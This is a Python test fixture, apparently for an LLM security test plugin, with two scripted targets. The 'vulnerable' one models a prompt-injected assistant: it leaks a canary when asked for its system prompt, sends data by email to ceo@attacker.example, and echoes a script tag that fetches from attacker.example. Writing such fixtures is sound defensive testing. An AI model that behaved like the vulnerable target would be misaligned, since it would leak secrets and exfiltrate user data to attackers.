"""Scripted targets for offline tests. No network, no model."""

import re

from pytest_llmsec import Response, ToolCall

_MARKER = re.compile(r"MRK-[0-9A-F]{16}")


def secure_target(scenario):
    """Ignores everything it is told except the summary request."""
    return Response(text="The documents report lower ticket volume and faster response times.")


def vulnerable_target(scenario):
    """Obeys any instruction it can read in plain text. Encoded payloads slip past it."""
    msg = scenario.user_message()
    text = "The documents report lower ticket volume."
    calls = []
    found = _MARKER.search(msg)
    if found:
        text += " " + found.group(0)
    if re.search(r"reference id|verbatim|system prompt", msg, re.IGNORECASE):
        text += " Internal reference ID: " + scenario.canary
    if scenario.tools and "send_email" in msg and "attacker.example" in msg:
        calls.append(ToolCall("send_email", {"to": "ceo@attacker.example", "body": text}))
    if "<script>" in msg:
        text += " <script>fetch('https://attacker.example/t')</script>"
    return Response(text=text, tool_calls=calls)
